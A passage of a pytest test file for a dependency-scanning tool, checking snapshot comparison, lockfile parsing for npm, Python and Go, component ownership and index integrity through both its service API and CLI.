    before = {p.name: p.read_bytes() for p in tmp_path.iterdir() if p.is_file()}
    comparison = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "before.json", "after.json"
    )
    assert comparison["comparable"] and comparison["read_only"]
    assert comparison["changes"]["resolved_added"][0]["version"] == "2.0.0"
    assert comparison["changes"]["resolved_removed"][0]["version"] == "1.0.0"
    assert comparison["counts"]["declarations_changed"] == 1
    declaration_change = comparison["changes"]["declarations_changed"][0]
    assert declaration_change["before_constraint"] == "^1.0.0"
    assert declaration_change["after_constraint"] == "^2.0.0"
    assert declaration_change["before_source"]["path"] == "package.json"
    assert declaration_change["after_source"]["path"] == "package.json"
    assert "resolved-version" in declaration_change["interpretation"]
    ambiguous_before = json.loads(before["before.json"])
    ambiguous_before["inventory"]["declarations"].append(
        {
            **ambiguous_before["inventory"]["declarations"][0],
            "constraint": None,
        }
    )
    (tmp_path / "ambiguous.json").write_text(json.dumps(ambiguous_before))
    ambiguous = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "ambiguous.json", "after.json"
    )
    assert ambiguous["counts"]["declarations_changed"] == 0
    (tmp_path / "ambiguous.json").unlink()
    missing_raw_before = json.loads(before["before.json"])
    missing_raw_before["inventory"]["declarations"][0]["constraint"] = {}
    (tmp_path / "missing-raw.json").write_text(json.dumps(missing_raw_before))
    missing_raw = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "missing-raw.json", "after.json"
    )
    assert missing_raw["counts"]["declarations_changed"] == 0
    (tmp_path / "missing-raw.json").unlink()
    missing_scope_before = json.loads(before["before.json"])
    missing_scope_before["inventory"]["declarations"][0].pop("scope")
    (tmp_path / "missing-scope.json").write_text(json.dumps(missing_scope_before))
    missing_scope = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "missing-scope.json", "after.json"
    )
    assert missing_scope["counts"]["declarations_changed"] == 0
    assert missing_scope["counts"]["resolved_added"] == 1
    (tmp_path / "missing-scope.json").unlink()
    missing_marker_before = json.loads(before["before.json"])
    missing_marker_after = json.loads(before["after.json"])
    missing_marker_before["inventory"]["declarations"][0].pop("marker")
    missing_marker_after["inventory"]["declarations"][0].pop("marker")
    (tmp_path / "missing-marker-before.json").write_text(
        json.dumps(missing_marker_before)
    )
    (tmp_path / "missing-marker-after.json").write_text(
        json.dumps(missing_marker_after)
    )
    missing_marker = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "missing-marker-before.json", "missing-marker-after.json"
    )
    assert missing_marker["counts"]["declarations_changed"] == 0
    for name in ("missing-marker-before.json", "missing-marker-after.json"):
        (tmp_path / name).unlink()
    for field in ("name", "ecosystem"):
        invalid_before = json.loads(before["before.json"])
        candidate = dict(invalid_before["inventory"]["declarations"][0])
        candidate["package"] = dict(candidate["package"])
        candidate["package"][field] = " "
        invalid_before["inventory"]["declarations"].append(candidate)
        path = f"invalid-{field}.json"
        (tmp_path / path).write_text(json.dumps(invalid_before))
        invalid = DependencyAgentService(tmp_path).compare_dependency_snapshots(
            path, "after.json"
        )
        assert invalid["counts"]["declarations_changed"] == 0
        (tmp_path / path).unlink()
    assert comparison["capabilities"]["security"]["state"] == "incomplete"
    assert not comparison["remediation_verified"]
    assert {p.name: p.read_bytes() for p in tmp_path.iterdir() if p.is_file()} == before

    # Exercise the real CLI with the same snapshots and preserve default JSON.
    checkout = Path(__file__).resolve().parents[1]

    def run_compare(after, *args):
        return subprocess.run(
            [
                sys.executable,
                "-m",
                "depcheck",
                "compare",
                str(tmp_path),
                "before.json",
                after,
                *args,
            ],
            cwd=checkout,
            capture_output=True,
            text=True,
        )

    json_result = run_compare("after.json")
    assert json_result.returncode == 0
    assert json.loads(json_result.stdout) == comparison
    changed = run_compare("after.json", "--fail-on-changes", "--offset", "100")
    assert changed.returncode == 1
    assert json.loads(changed.stdout)["counts"]["resolved_added"] == 1
    unchanged = run_compare("before.json", "--fail-on-changes")
    assert unchanged.returncode == 0
    assert json.loads(unchanged.stdout)["capabilities"]["security"]["state"] == (
        "incomplete"
    )
    text_result = run_compare("after.json", "--format", "text")
    assert text_result.returncode == 0
    assert "Comparable: True" in text_result.stdout
    assert (
        "resolved_added:" in text_result.stdout
        and '"version": "2.0.0"' in text_result.stdout
    )
    assert (
        "resolved_removed:" in text_result.stdout
        and '"version": "1.0.0"' in text_result.stdout
    )
    assert (
        "snapshot.incomplete" in text_result.stdout
        and "Remediation verified: False" in text_result.stdout
    )
    assert "Next offset: None" in text_result.stdout
    assert (
        run_compare("after.json", "--format", "text", "--fail-on-changes").returncode
        == 1
    )
    assert {p.name: p.read_bytes() for p in tmp_path.iterdir() if p.is_file()} == before
    assert not (tmp_path / ".depcheck").exists()

    incompatible = json.loads(before["after.json"])
    incompatible["metadata"]["snapshot"]["selection_key"] = "0" * 64
    (tmp_path / "incompatible.json").write_text(json.dumps(incompatible))
    result = run_compare("incompatible.json", "--format", "text")
    assert result.returncode == 0
    assert (
        "Comparable: False" in result.stdout
        and "snapshot.incompatible" in result.stdout
    )
    assert (
        "resolved_added:" not in result.stdout
        and "resolved_removed:" not in result.stdout
    )
    assert run_compare("incompatible.json", "--fail-on-changes").returncode == 2

    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "packages": {
                    "node_modules/tool": {"version": "2.0.0"},
                    "node_modules/extra": {"version": "3.0.0"},
                }
            }
        )
    )
    extra = RepositoryScanner().scan(
        tmp_path, RepositoryScanOptions(security=False, compatibility=False)
    )
    (tmp_path / "extra.json").write_text(json.dumps(extra.to_dict()))
    page = run_compare("extra.json", "--format", "text", "--limit", "1")
    assert page.returncode == 0 and "Next offset: 1" in page.stdout
    assert page.stdout.count("resolved_added:") == 1
    incompatible["schema"] = "different.schema"
    (tmp_path / "incompatible.json").write_text(json.dumps(incompatible))
    invalid = run_compare("incompatible.json", "--format", "text")
    assert invalid.returncode == 2 and "depcheck.scan.v1" in invalid.stderr
    assert run_compare("incompatible.json", "--fail-on-changes").returncode == 2


def test_snapshot_comparison_preserves_npm_context_only_changes(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies":{"tool":"1.0.0"}}')
    snapshots = []
    for filename, optional, operating_system in (
        ("before.json", False, "darwin"),
        ("after.json", True, "linux"),
    ):
        (tmp_path / "package-lock.json").write_text(
            json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "node_modules/tool": {
                            "version": "1.0.0",
                            "optional": optional,
                            "os": [operating_system],
                        }
                    },
                }
            )
        )
        snapshot = (
            RepositoryScanner()
            .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
            .to_dict()
        )
        snapshots.append(snapshot)
        (tmp_path / filename).write_text(json.dumps(snapshot))

    before = {p.name: p.read_bytes() for p in tmp_path.iterdir() if p.is_file()}
    service = DependencyAgentService(tmp_path)
    comparison = service.compare_dependency_snapshots("before.json", "after.json")
    assert comparison["comparable"] and comparison["read_only"]
    assert comparison["counts"]["resolved_added"] == 1
    assert comparison["counts"]["resolved_removed"] == 1
    added = comparison["changes"]["resolved_added"][0]
    removed = comparison["changes"]["resolved_removed"][0]
    assert added["version"] == removed["version"] == "1.0.0"
    assert added["instance"] == removed["instance"] == "node_modules/tool"
    assert added["metadata"]["context"]["optional"] is True
    assert removed["metadata"]["context"]["optional"] is False
    assert added["metadata"]["context"]["os"] == ["linux"]
    assert removed["metadata"]["context"]["os"] == ["darwin"]
    assert added["metadata"]["activation"] == "unknown"
    assert comparison["counts"]["edges_added"] == 0
    assert comparison["counts"]["edges_removed"] == 0
    assert not comparison["remediation_verified"]
    assert {p.name: p.read_bytes() for p in tmp_path.iterdir() if p.is_file()} == before
    assert not (tmp_path / ".depcheck").exists()

    # An absent additive field and its default carry the same assertion.
    snapshots[0]["inventory"]["resolved_dependencies"][0].pop("metadata")
    snapshots[1]["inventory"]["resolved_dependencies"][0]["metadata"] = {}
    for filename, snapshot in zip(("before.json", "after.json"), snapshots):
        (tmp_path / filename).write_text(json.dumps(snapshot))
    equivalent = service.compare_dependency_snapshots("before.json", "after.json")
    assert equivalent["counts"]["resolved_added"] == 0
    assert equivalent["counts"]["resolved_removed"] == 0


def test_snapshot_comparison_pairs_only_matching_pep508_registry_context(tmp_path):
    service = DependencyAgentService(tmp_path)
    snapshots = {}
    for name, requirement in (
        ("before", 'requests[socks]>=2.31,<3; python_version >= "3.8"'),
        ("after", 'requests[socks]>=2.32,<3; python_version >= "3.8"'),
    ):
        (tmp_path / "requirements.txt").write_text(requirement + "\n")
        snapshot = (
            RepositoryScanner()
            .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
            .to_dict()
        )
        snapshots[name] = snapshot
        (tmp_path / f"{name}.json").write_text(json.dumps(snapshot))

    comparison = service.compare_dependency_snapshots("before.json", "after.json")
    assert comparison["counts"]["declarations_changed"] == 1
    assert (
        comparison["changes"]["declarations_changed"][0]["before_constraint"]
        == "<3,>=2.31"
    )
    assert (
        comparison["changes"]["declarations_changed"][0]["after_constraint"]
        == "<3,>=2.32"
    )
    assert comparison["counts"]["declarations_added"] == 1
    assert comparison["counts"]["declarations_removed"] == 1
    change = comparison["changes"]["declarations_changed"][0]
    assert change["before_source"]["path"] == "requirements.txt"
    assert change["after_source"]["path"] == "requirements.txt"
    cli_result = subprocess.run(
        [
            sys.executable,
            "-m",
            "depcheck",
            "compare",
            str(tmp_path),
            "before.json",
            "after.json",
        ],
        cwd=Path(__file__).resolve().parents[1],
        capture_output=True,
        text=True,
    )
    assert cli_result.returncode == 0
    cli_comparison = json.loads(cli_result.stdout)
    assert cli_comparison["counts"]["declarations_changed"] == 1
    assert (
        cli_comparison["changes"]["declarations_added"][0]["metadata"][
            "raw_requirement"
        ]
        == 'requests[socks]>=2.32,<3; python_version >= "3.8"'
    )

    unbounded_root = tmp_path / "unbounded-project"
    unbounded_root.mkdir()
    for name, requirements in (
        (
            "unbounded-before",
            'requests[socks]>=2.31,<3; python_version >= "3.8"\n'
            'requests[socks]; python_version >= "3.8"\n',
        ),
        (
            "unbounded-after",
            'requests[socks]>=2.32,<3; python_version >= "3.8"\n',
        ),
    ):
        (unbounded_root / "requirements.txt").write_text(requirements)
        snapshot = (
            RepositoryScanner()
            .scan(
                unbounded_root,
                RepositoryScanOptions(security=False, compatibility=False),
            )
            .to_dict()
        )
        (tmp_path / f"{name}.json").write_text(json.dumps(snapshot))

    unbounded_change = service.compare_dependency_snapshots(
        "unbounded-before.json", "unbounded-after.json"
    )
    assert unbounded_change["counts"]["declarations_changed"] == 0
    assert unbounded_change["counts"]["declarations_added"] == 1
    assert unbounded_change["counts"]["declarations_removed"] == 2
    assert {
        declaration["constraint"]["raw"]
        for declaration in unbounded_change["changes"]["declarations_removed"]
    } == {"", "<3,>=2.31"}

    def compare_variant(after):
        (tmp_path / "variant.json").write_text(json.dumps(after))
        return service.compare_dependency_snapshots("before.json", "variant.json")

    before_declaration = snapshots["before"]["inventory"]["declarations"][0]
    after = json.loads(json.dumps(snapshots["after"]))
    declaration = after["inventory"]["declarations"][0]
    declaration["metadata"]["extras"] = ["security"]
    declaration["metadata"]["raw_requirement"] = (
        'requests[security]>=2.32,<3; python_version >= "3.8"'
    )
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    declaration = after["inventory"]["declarations"][0]
    declaration["marker"] = 'python_version < "3.8"'
    declaration["metadata"]["raw_requirement"] = (
        'requests[socks]>=2.32,<3; python_version < "3.8"'
    )
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    after["inventory"]["declarations"][0]["metadata"]["group"] = "dev"
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    after["inventory"]["declarations"][0]["scope"] = "dev"
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    after["inventory"]["declarations"][0]["metadata"]["raw_requirement"] = (
        'requests[socks]>=2.33,<3; python_version >= "3.8"'
    )
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    declaration = after["inventory"]["declarations"][0]
    declaration["metadata"]["origin"] = {
        "kind": "registry",
        "public": False,
        "assertion": {"registry": "https://packages.example/simple"},
    }
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    after = json.loads(json.dumps(snapshots["after"]))
    declaration = after["inventory"]["declarations"][0]
    declaration["metadata"]["origin"] = {
        "kind": "url",
        "public": False,
        "assertion": {"url": "https://packages.example/requests.whl"},
    }
    declaration["metadata"]["raw_requirement"] = (
        "requests @ https://packages.example/requests.whl"
    )
    assert compare_variant(after)["counts"]["declarations_changed"] == 0

    ambiguous = json.loads(json.dumps(snapshots["before"]))
    ambiguous["inventory"]["declarations"].append(before_declaration)
    (tmp_path / "ambiguous.json").write_text(json.dumps(ambiguous))
    assert (
        service.compare_dependency_snapshots("ambiguous.json", "after.json")["counts"][
            "declarations_changed"
        ]
        == 0
    )


def test_snapshot_comparison_preserves_go_checksum_only_changes(tmp_path):
    (tmp_path / "go.mod").write_text("module example.com/app\n")
    checksum_file = tmp_path / "go.sum"
    for name, encoded in (
        ("before.json", "A" * 43 + "="),
        ("after.json", "B" * 42 + "A="),
    ):
        checksum_file.write_text("example.com/dep v1.0.0 h1:" + encoded + "\n")
        result = RepositoryScanner().scan(
            tmp_path, RepositoryScanOptions(security=False)
        )
        (tmp_path / name).write_text(json.dumps(result.to_dict()))
    original = checksum_file.read_bytes()
    comparison = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "before.json", "after.json"
    )
    assert comparison["comparable"] and comparison["read_only"]
    assert comparison["counts"]["declarations_added"] == 1
    assert comparison["counts"]["declarations_removed"] == 1
    added = comparison["changes"]["declarations_added"][0]
    removed = comparison["changes"]["declarations_removed"][0]
    assert added["metadata"]["checksum"] != removed["metadata"]["checksum"]
    assert added["metadata"]["integrity_verified"] is False
    assert not comparison["remediation_verified"]
    assert (
        checksum_file.read_bytes() == original and not (tmp_path / ".depcheck").exists()
    )
    result = subprocess.run(
        [
            sys.executable,
            "-m",
            "depcheck",
            "compare",
            str(tmp_path),
            "before.json",
            "after.json",
            "--format",
            "text",
        ],
        cwd=Path(__file__).resolve().parents[1],
        capture_output=True,
        text=True,
    )
    assert result.returncode == 0
    assert (
        "declarations_added:" in result.stdout
        and "declarations_removed:" in result.stdout
    )
    assert "Remediation verified: False" in result.stdout
    assert "upgrade" not in result.stdout.lower()


@pytest.mark.parametrize(
    "repository_id,comparable", [(None, False), ("team/repo", True)]
)
def test_snapshot_explicit_identity_is_portable(tmp_path, repository_id, comparable):
    from depcheck.evidence.compare import compare_snapshots

    snapshots = []
    for name, version in (("first", "1.0.0"), ("second", "2.0.0")):
        root = tmp_path / name
        root.mkdir()
        (root / "package.json").write_text(
            json.dumps({"dependencies": {"lib": version}})
        )
        if repository_id:
            (root / ".depcheck.toml").write_text(f'repository-id = "{repository_id}"\n')
        snapshots.append(
            RepositoryScanner()
            .scan(root, RepositoryScanOptions(security=False))
            .to_dict()
        )
    for name, snapshot in zip(("before.json", "after.json"), snapshots):
        (tmp_path / name).write_text(json.dumps(snapshot))
    result = compare_snapshots(tmp_path, "before.json", "after.json", limit=20)
    assert result["comparable"] is comparable
    if comparable:
        assert result["counts"]["declarations_added"] == 1
        assert not result["remediation_verified"]
        assert snapshots[0]["metadata"]["snapshot"]["identity_source"] == "configured"


@pytest.mark.parametrize(
    "value", ['""', "42", '"bad\\nidentity"', '"' + "a" * 257 + '"']
)
def test_snapshot_identity_rejects_invalid_values(tmp_path, value):
    from depcheck.core.config import ConfigurationError, load_project_config

    (tmp_path / ".depcheck.toml").write_text(f"repository-id = {value}\n")
    with pytest.raises(ConfigurationError):
        load_project_config(tmp_path)


def test_snapshot_comparison_refuses_legacy_identity_and_outside_paths(tmp_path):

    snapshot = (
        RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False))
        .to_dict()
    )
    (tmp_path / "current.json").write_text(json.dumps(snapshot))
    snapshot["metadata"].pop("snapshot", None)
    (tmp_path / "old.json").write_text(json.dumps(snapshot))
    result = DependencyAgentService(tmp_path).compare_dependency_snapshots(
        "old.json", "current.json"
    )
    assert not result["comparable"] and not result["changes"]
    assert any(d["code"] == "snapshot.incompatible" for d in result["diagnostics"])
    with pytest.raises((PermissionError, ValueError)):
        DependencyAgentService(tmp_path).compare_dependency_snapshots(
            "../outside.json", "current.json"
        )


def test_component_update_handoff_selects_owner_and_keeps_verification_pending(
    tmp_path,
):
    for name in ("a", "b"):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            f'[project]\nname="{name}"\nversion="1.0"\ndependencies=[]\n'
        )
        (component / "requirements.txt").write_text("PyYAML==6.0.2\n")
        (component / "main.py").write_text("import yaml\n")
    service = DependencyAgentService(tmp_path)
    ambiguous = service.plan_dependency_updates({"pyyaml": "6.0.3"})
    assert any(d["code"] == "update.ambiguous-target" for d in ambiguous["diagnostics"])
    result = service.plan_dependency_updates(
        {"pyyaml": "6.0.3"}, project_id="pypi:python:a"
    )
    assert [p["file"] for p in result["plans"]] == ["a/requirements.txt"]
    assert result["project_id"] == "pypi:python:a"
    assert result["handoff"]["status"] == "ready"
    assert all(
        check["status"] == "not-run" for check in result["handoff"]["verification"]
    )
    assert (tmp_path / "a/requirements.txt").read_text() == "PyYAML==6.0.2\n"


def test_named_python_components_keep_separate_inventory_usage_and_updates(tmp_path):

    for name, requirement, module in (
        ("a", "PyYAML==6.0.2", "yaml"),
        ("b", "scikit-learn==1.5.0", "sklearn"),
    ):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            f'[project]\nname="{name}"\nversion="1.0"\ndependencies=["{requirement}"]\n'
        )
        (component / "main.py").write_text(f"import {module}\n")
    result = RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    assert {b.project.project_id for b in result.bundles} == {
        "pypi:python:a",
        "pypi:python:b",
    }
    assert result.capability("dependency_hygiene").complete
    assert not result.findings
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    context = service.repository_context()
    assert not context["stale"] and context["scope"]["repository_complete"]
    explanation = service.explain_dependency("pyyaml", project_id="pypi:python:a")
    assert explanation["usage_complete"] and explanation["evidence_complete"]
    assert {u["location"]["path"] for u in explanation["usages"]} == {"a/main.py"}
    (tmp_path / "a/main.py").write_text("import yaml\nimport sklearn\n")
    assert service.repository_context()["stale"]


def test_nested_python_components_do_not_share_local_module_names(tmp_path):

    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname="root"\nversion="1.0"\ndependencies=["PyYAML==6.0.2"]\n'
    )
    (tmp_path / "main.py").write_text("import yaml\n")
    child = tmp_path / "child"
    child.mkdir()
    (child / "pyproject.toml").write_text(
        '[project]\nname="child"\nversion="1.0"\ndependencies=[]\n'
    )
    (child / "yaml.py").write_text("value = 1\n")
    result = RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    root = next(b for b in result.bundles if b.project.project_id == "pypi:python:.")
    assert {u.mapped_package.name for u in root.usages} == {"pyyaml"}
    assert root.source_files == (tmp_path / "main.py",)
    assert not result.findings


def test_independent_python_components_do_not_establish_duplicate_installations(
    tmp_path,
):
    for name in ("gateway", "security"):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            '[project]\ndependencies=["cryptography>=45"]\n'
        )
    result = RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    assert not any(
        f.code in {"declaration.duplicate", "declaration.conflict"}
        for f in result.findings
    )
    assert any(
        d.code == "analysis.python-component-scope-ambiguous"
        for d in result.diagnostics
    )
    assert not result.capability("dependency_hygiene").complete


def test_disjoint_python_components_keep_aggregate_ownership_unknown(tmp_path):

    for name, requirement, module in (
        ("a", "PyYAML==6.0.2", "sklearn"),
        ("b", "scikit-learn==1.5.0", "yaml"),
    ):
        component = tmp_path / name
        component.mkdir()
        (component / "pyproject.toml").write_text(
            f'[project]\ndependencies=["{requirement}"]\n'
        )
        (component / "app.py").write_text(f"import {module}\n")
    scanner = RepositoryScanner()
    options = RepositoryScanOptions(security=False, compatibility=False)
    aggregate = scanner.scan(tmp_path, options)
    assert not aggregate.capability("dependency_hygiene").complete
    assert any(
        item.code == "analysis.python-component-scope-ambiguous"
        for item in aggregate.diagnostics
    )
    assert not aggregate.findings
    for component in ("a", "b"):
        narrowed = scanner.scan(tmp_path / component, options)
        assert any(item.code == "dependency.missing" for item in narrowed.findings)
        assert narrowed.capability("dependency_hygiene").complete
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    explanation = service.explain_dependency("pyyaml")
    assert not explanation["usage_complete"]
    assert not explanation["evidence_complete"]


def test_configured_python_roots_separate_anonymous_components(tmp_path):
    (tmp_path / ".depcheck.toml").write_text('python-roots = ["a", "b"]\n')
    for name, package, imported in (
        ("a", "requests", "requests"),
        ("b", "urllib3", "urllib3"),
    ):
        component = tmp_path / name
        component.mkdir()
        (component / "requirements.txt").write_text(f"{package}==1.0.0\n")
        (component / "main.py").write_text(f"import {imported}\n")
    result = RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    assert {b.project.project_id for b in result.bundles} == {
        "pypi:python:a",
        "pypi:python:b",
    }
    assert not any(
        f.code in {"dependency.missing", "dependency.unused"} for f in result.findings
    )
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    assert (
        len(
            service.explain_dependency("requests", project_id="pypi:python:a")["usages"]
        )
        == 1
    )
    preview = service.plan_dependency_updates(
        {"requests": "==2.0.0"}, project_id="pypi:python:a"
    )
    assert "error" not in preview
    assert preview["project_id"] == "pypi:python:a"
    assert [p["file"] for p in preview["plans"]] == ["a/requirements.txt"]
    assert "requests==2.0.0" in preview["plans"][0]["preview"]
    assert (tmp_path / "a/requirements.txt").read_text() == "requests==1.0.0\n"
    assert (tmp_path / "b/requirements.txt").read_text() == "urllib3==1.0.0\n"


def test_uv_workspace_members_keep_ownership_and_shared_activation_unknown(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname="root"\nversion="1"\n[tool.uv.workspace]\nmembers=["packages/*"]\n'
    )
    (tmp_path / "uv.lock").write_text(
        'version=1\n[[package]]\nname="requests"\nversion="2.31.0"\nsource={registry="https://pypi.org/simple"}\n'
    )
    member = tmp_path / "packages/member"
    member.mkdir(parents=True)
    (member / "pyproject.toml").write_text(
        '[project]\nname="member"\nversion="1"\ndependencies=["requests>=2"]\n'
    )
    (member / "main.py").write_text("import requests\n")
    result = RepositoryScanner().scan(tmp_path, RepositoryScanOptions(security=False))
    bundles = {b.project.project_id: b for b in result.bundles}
    assert set(bundles) == {"pypi:python:.", "pypi:python:packages/member"}
    assert {
        d.package.name for d in bundles["pypi:python:packages/member"].declarations
    } == {"requests"}
    assert not bundles["pypi:python:packages/member"].resolved
    for bundle in bundles.values():
        assert any(
            d.code == "resolution.uv-workspace-activation-unknown"
            for d in bundle.diagnostics
        )
        assert not next(
            c for c in bundle.capabilities if c.name == "resolution"
        ).complete


@pytest.mark.parametrize("selected", [False, True])
def test_uv_fork_context_survives_refresh_and_read_only_queries(tmp_path, selected):
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname="app"\nversion="1"\ndependencies=["foo>=1"]\n'
    )
    path = tmp_path / "uv.lock"
    path.write_text(
        'version=1\nrequires-python=">=3.9"\n'
        "resolution-markers=[\"sys_platform == 'win32'\", \"sys_platform != 'win32'\"]\n"
        '[[package]]\nname="foo"\nversion="1.0.0"\nsource={registry="https://pypi.org/simple"}\n'
        "resolution-markers=[\"sys_platform == 'win32'\"]\n"
        '[[package]]\nname="foo"\nversion="1.0.0"\nsource={registry="https://pypi.org/simple"}\n'
        "resolution-markers=[\"sys_platform != 'win32'\"]\n"
    )
    (tmp_path / "main.py").write_text("import foo\n")
    service = DependencyAgentService(tmp_path)
    selection = {"project_ids": ["pypi:python:."]} if selected else {}
    service.index_repository(**selection)
    index = tmp_path / ".depcheck/index.sqlite3"
    before = index.read_bytes(), index.stat().st_mtime_ns
    explanation = service.explain_dependency("foo", project_id="pypi:python:.")
    assert not explanation["evidence_complete"] and explanation["usage_complete"]
    resolutions = explanation["resolutions"]
    assert len(resolutions) == 2
    assert len({r["instance"] for r in resolutions}) == 2
    assert [
        r["origin"]["lock"]["package"]["resolution-markers"] for r in resolutions
    ] == [
        ["sys_platform == 'win32'"],
        ["sys_platform != 'win32'"],
    ]
    assert (index.read_bytes(), index.stat().st_mtime_ns) == before
    refreshed = service.index_repository(**selection)
    if not selected:
        assert refreshed["parsed_manifest_files"] == 0
    again = service.explain_dependency("foo", project_id="pypi:python:.")
    assert again["resolutions"] == resolutions


@pytest.mark.parametrize("selected", [False, True])
def test_npm_resolution_context_survives_index_and_read_only_queries(
    tmp_path, selected
):
    import sqlite3

    (tmp_path / "package.json").write_text(
        '{"dependencies":{"parent":"1.0.0","tool":"1.0.0"}}'
    )
    (tmp_path / "main.js").write_text('import "tool";\n')
    (tmp_path / "package-lock.json").write_text(
        json.dumps(
            {
                "lockfileVersion": 3,
                "packages": {
                    "node_modules/parent": {
                        "version": "1.0.0",
                        "dependencies": {"tool": "^1"},
                    },
                    "node_modules/tool": {
                        "version": "1.0.0",
                        "optional": True,
                        "os": ["darwin"],
                        "cpu": ["arm64"],
                        "hasInstallScript": True,
                    },
                    "node_modules/parent/node_modules/tool": {
                        "version": "1.0.0",
                        "peer": True,
                        "os": ["linux"],
                        "cpu": ["x64"],
                        "libc": ["glibc"],
                    },
                },
            }
        )
    )
    service = DependencyAgentService(tmp_path)
    project_id = "npm:npm:."
    selection = {"project_ids": [project_id]} if selected else {}
    service.index_repository(**selection)
    index = tmp_path / ".depcheck/index.sqlite3"
    before = index.read_bytes(), index.stat().st_mtime_ns
    inventory = service.query_dependencies(search="tool", project_id=project_id)
    explanation = service.explain_dependency("tool", project_id=project_id)
    assert inventory["dependencies"][0]["resolutions"] == explanation["resolutions"]
    resolutions = {row["instance"]: row for row in explanation["resolutions"]}
    assert set(resolutions) == {
        "node_modules/tool",
        "node_modules/parent/node_modules/tool",
    }
    optional = resolutions["node_modules/tool"]["metadata"]
    peer = resolutions["node_modules/parent/node_modules/tool"]["metadata"]
    assert optional["context"]["optional"] is True
    assert optional["context"]["os"] == ["darwin"]
    assert optional["context"]["cpu"] == ["arm64"]
    assert optional["context"]["hasInstallScript"] is True
    assert peer["context"]["peer"] is True
    assert peer["context"]["os"] == ["linux"]
    assert peer["context"]["cpu"] == ["x64"]
    assert peer["context"]["libc"] == ["glibc"]
    assert optional["activation"] == peer["activation"] == "unknown"
    assert explanation["resolved_versions"] == ["1.0.0"]
    assert not explanation["evidence_complete"]
    assert (index.read_bytes(), index.stat().st_mtime_ns) == before

    refreshed = service.index_repository(**selection)
    assert refreshed["status"] == "current"
    after_refresh = index.read_bytes(), index.stat().st_mtime_ns
    again = service.explain_dependency("tool", project_id=project_id)
    assert again["resolutions"] == explanation["resolutions"]
    assert (index.read_bytes(), index.stat().st_mtime_ns) == after_refresh

    for raw, message in (
        ("[]", "object"),
        ('{"x":1e400}', "finite"),
        ('{"x":"\\ud800"}', "Unicode"),
    ):
        with closing(sqlite3.connect(index)) as connection, connection:
            connection.execute(
                "UPDATE resolved_dependencies SET metadata_json=? WHERE instance_id=?",
                (raw, "node_modules/tool"),
            )
        corrupted = index.read_bytes(), index.stat().st_mtime_ns
        with pytest.raises(ValueError, match=message):
            service.query_dependencies(search="tool", project_id=project_id)
        with pytest.raises(ValueError, match=message):
            service.explain_dependency("tool", project_id=project_id)
        assert (index.read_bytes(), index.stat().st_mtime_ns) == corrupted


def test_root_only_uv_workspace_keeps_index_capabilities_consistent(tmp_path):
    (tmp_path / "pyproject.toml").write_text("[tool.uv.workspace]\nmembers=[]\n")
    (tmp_path / "requirements.txt").write_text("requests==2.31.0\n")
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    assert not service.explain_dependency("requests")["evidence_complete"]


@pytest.mark.parametrize("value", ['["../escape"]', '["a", "a"]', '["missing"]'])
def test_python_roots_reject_invalid_scopes(tmp_path, value):
    from depcheck.core.config import ConfigurationError, load_project_config

    (tmp_path / ".depcheck.toml").write_text(f"python-roots = {value}\n")
    with pytest.raises(ConfigurationError):
        load_project_config(tmp_path)


@pytest.mark.parametrize("suffix", ["css", "scss", "sass"])
@pytest.mark.parametrize("filtered", [False, True])
def test_styles_preserve_usage_status_and_invalidate_index(tmp_path, suffix, filtered):

    (tmp_path / "package.json").write_text('{"dependencies":{"normalize.css":"8.0.1"}}')
    style = tmp_path / f"styles.{suffix}"
    style.write_text('@import "normalize.css";\n')
    result = RepositoryScanner().scan(
        tmp_path, RepositoryScanOptions(security=False, compatibility=False)
    )
    assert not any(item.code == "dependency.unused" for item in result.findings)
    assert result.metadata["coverage"]["uncovered"]
    assert any(
        item["reason"]
        == (
            "usage.unsupported-css-scope"
            if suffix == "css"
            else "usage.unsupported-source"
        )
        for item in result.metadata["coverage"]["uncovered"]
    )
    service = DependencyAgentService(tmp_path)
    selection = {"ecosystems": ["npm"]} if filtered else {}
    service.index_repository(**selection)
    explanation = service.explain_dependency("normalize.css")
    assert not explanation["usage_complete"]
    if suffix == "css":
        assert explanation["usages"][0]["reference"] == "normalize.css"
        assert explanation["usages"][0]["scope"] == "unknown"
    style.write_text('@import "other-package";\n')
    assert service.repository_context()["stale"]
    service.index_repository(**selection)
    assert not service.repository_context()["stale"]
    assert not service.explain_dependency("normalize.css")["usage_complete"]
    style.unlink()
    assert service.repository_context()["stale"]


def test_uncovered_manifest_is_not_an_empty_complete_repository(tmp_path):

    manifest = tmp_path / "composer.json"
    manifest.write_text('{"require":{"vendor/package":"1.0.0"}}')
